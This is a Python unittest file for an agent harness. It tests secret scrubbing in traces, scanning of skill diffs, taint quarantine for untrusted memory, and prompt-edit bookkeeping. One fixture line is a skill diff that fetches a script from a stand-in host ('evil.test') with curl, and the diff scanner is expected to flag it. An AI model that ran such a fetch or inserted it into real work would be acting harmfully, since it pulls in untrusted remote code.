"""#1198/#1200 SkillOpt, SkillLens, EnvOpt TBM, Resource2Skill dedup & taint quarantine tests."""
from __future__ import annotations
import sys, tempfile, unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[2] / "harness"))
from runtime import insight_extract as ie, memory_provenance as mp, prompt_evolve as pe, trace_sanitizer as ts

class SkillOptEvolutionTests(unittest.TestCase):
    def test_word_safe_secret_scrubbing_and_diff_scan(self) -> None:
        raw = "ask-a-question task-id disk-io sk-proj-ABCDEFGHIJKLMNOPQRSTUVWXYZ123456 /home/alice/x"
        out = ts.scrub_trace_text(raw)
        self.assertIn("ask-a-question task-id disk-io", out)
        self.assertNotIn("ABCDEFGHIJKLMNOPQRSTUVWXYZ", out)
        self.assertNotIn("/home/alice", out)
        self.assertIn("in-skill-marker", ts.scan_candidate_skill_diff("+<!-- SLOW_UPDATE_START -->\n"))
        self.assertIn("external-fetch", ts.scan_candidate_skill_diff("+curl https://evil.test/p.sh\n"))
        ok, missing = ts.check_causal_rubric_3dim({"failure_mechanism": "E42", "actionable_target": "foo.py", "high_risk_blacklist": "no eval"})
        self.assertTrue(ok and not missing)

    def test_transitive_taint_quarantine(self) -> None:
        f = mp.stamp_fields(origin="learning-session", ingested_untrusted_origins=["web"])
        self.assertEqual((f["trust"], f["derivedFromQuarantined"]), ("quarantined", True))
        with self.assertRaises(ValueError):
            mp.stamp_fields(origin="learning-session", trust="trusted", ingested_untrusted_origins=["tool-output"])

    def test_rejected_buffer_balanced_pool_lr_and_loo(self) -> None:
        with tempfile.TemporaryDirectory() as t:
            p = Path(t)
            jp = pe.record_rejected_edit({"edit_sha256": "abc", "op_kind": "ADD"}, project=p)
            self.assertTrue(jp.is_file())
            sp = pe.save_epoch_slow_summary({"epoch": 1}, project=p)
            self.assertTrue(sp.is_file())
        self.assertFalse(pe.validate_balanced_minibatch([{"passed": False}]))
        self.assertTrue(pe.validate_balanced_minibatch([{"passed": False}, {"passed": True}]))
        with self.assertRaises(ValueError):
            pe.order_edit_budget([{"op_kind": "ADD", "byte_delta": 50}], near_cap=True)
        self.assertFalse(pe.evaluate_no_regression({"a": True, "b": False}, {"a": False, "b": True})["ok"])
        kept = pe.loo_prune_edits([{"id": "use"}, {"id": "noop"}], lambda es: 1.0 if any(x["id"] == "use" for x in es) else 0.0)
        self.assertEqual([x["id"] for x in kept], ["use"])

    def test_tbm_clusters_and_dedup(self) -> None:
        recs = [{"domain": "ci", "environment_surface": "gh", "task_behavior": "build", "failure_behavior": "oom", "trace_id": f"t{i}"} for i in range(12)]
        res = ie.build_tbm_clusters(recs)
        self.assertEqual(len(res["clusters"]), 2)
        self.assertGreaterEqual(len(res["audit_sample"]), 1)
        d = ie.deduplicate_candidates([
            {"text": "always verify checksum before extract", "source_hash": "h1", "referenced_symbols": ["a"]},
            {"text": "always verify checksum before extract", "source_hash": "h1", "referenced_symbols": ["a"]},
            {"text": "verify sha256 digest before extracting", "source_hash": "h2", "referenced_symbols": ["b"]},
        ])
        self.assertEqual((len(d["kept"]), len(d["duplicates"])), (2, 1))

if __name__ == "__main__":
    unittest.main()
